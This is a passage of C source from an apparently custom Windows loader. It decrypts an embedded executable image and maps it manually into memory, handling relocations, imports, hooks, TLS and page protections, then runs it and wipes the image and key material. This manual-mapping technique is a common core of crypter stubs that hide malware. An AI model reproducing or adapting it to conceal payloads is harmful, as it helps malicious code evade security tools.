    for (WORD i = 0; i < img.num_sections; i++) {
        const IMAGE_SECTION_HEADER *sec = &img.sections[i];
        ULONG raw_size = sec->SizeOfRawData;
        if (raw_size == 0) continue;
        ULONG va = sec->VirtualAddress;
        ULONG raw_ptr = sec->PointerToRawData;
        if (va >= img.size_of_image || raw_size > img.size_of_image - va ||
            raw_ptr > plain_len || raw_size > plain_len - raw_ptr) {
            goto cleanup;
        }
        cs_copy_drip(base + va, plain + raw_ptr, raw_size);
    }
    uint64_t delta = (uint64_t)(uintptr_t)base - img.preferred_base;
    if (!cs_apply_relocations(base, img.size_of_image, &img, delta)) goto cleanup;
    if (!cs_resolve_imports(base, &img)) goto cleanup;
    if (!cs_resolve_delay_imports(base, &img)) goto cleanup;
    cs_apply_hooks();
    if (!cs_setup_image_tls(base, &img)) goto cleanup;
    cs_register_exceptions(base, &img);
    cs_register_cfg(base, &img);

    /* Apply W^X protections: headers read-only then sections per flags. */
    for (WORD i = 0; i < img.num_sections; i++) {
        const IMAGE_SECTION_HEADER *sec = &img.sections[i];
        ULONG map_size = sec->Misc.VirtualSize > sec->SizeOfRawData
                             ? sec->Misc.VirtualSize
                             : sec->SizeOfRawData;
        if (map_size == 0) continue;
        DWORD prot = cs_section_protect(sec->Characteristics);
        DWORD old = 0;
        if (!prot || !api->VirtualProtect(base + sec->VirtualAddress, map_size, prot, &old)) goto cleanup;
    }
    {
        DWORD old = 0;
        ULONG hdr = (img.size_of_headers + 0xfff) & ~0xfff;
        if (hdr > img.size_of_image) hdr = img.size_of_image;
        if (!api->VirtualProtect(base, hdr, PAGE_READONLY, &old)) goto cleanup;
    }
    g_image_base = base;
    g_image_size = img.size_of_image;
    api->FlushInstructionCache(api->GetCurrentProcess(), base, img.size_of_image);

    cs_call_tls_callbacks(DLL_PROCESS_ATTACH);
    typedef int (*core_entry_t)(void);
    core_entry_t entry = (core_entry_t)(base + img.entry_rva);
    int rc = entry();
    cs_call_tls_callbacks(DLL_PROCESS_DETACH);
    if (g_main_tls_arr) {
        cs_set_tls_array(g_main_tls_old);
        if (g_main_tls_block) api->VirtualFree(g_main_tls_block, 0, MEM_RELEASE);
        api->VirtualFree(g_main_tls_arr, 0, MEM_RELEASE);
        g_main_tls_arr = NULL;
        g_main_tls_block = NULL;
        g_has_tls = 0;
    }
    /* Core entry normally runs until ExitProcess; if it returns, tear down
     * the mapped core image (wipe + release) and key material so the loader
     * has a complete runtime-unload path. */
    (void)ok;
    if (base && img.size_of_image > 0) {
        cs_cleanup_image(base, img.size_of_image);
        g_image_base = NULL;
        g_image_size = 0;
    }
    cs_zero(plain, plain_len);
    api->VirtualFree(plain, 0, MEM_RELEASE);
    return rc;

cleanup:
    cs_zero(plain, plain_len);
    api->VirtualFree(plain, 0, MEM_RELEASE);
    if (g_main_tls_arr) {
        cs_set_tls_array(g_main_tls_old);
        if (g_main_tls_block) api->VirtualFree(g_main_tls_block, 0, MEM_RELEASE);
        api->VirtualFree(g_main_tls_arr, 0, MEM_RELEASE);
        g_main_tls_arr = NULL;
        g_main_tls_block = NULL;
    }
    g_has_tls = 0;
    cs_cleanup_image(base, img.size_of_image);
    return 5;
}
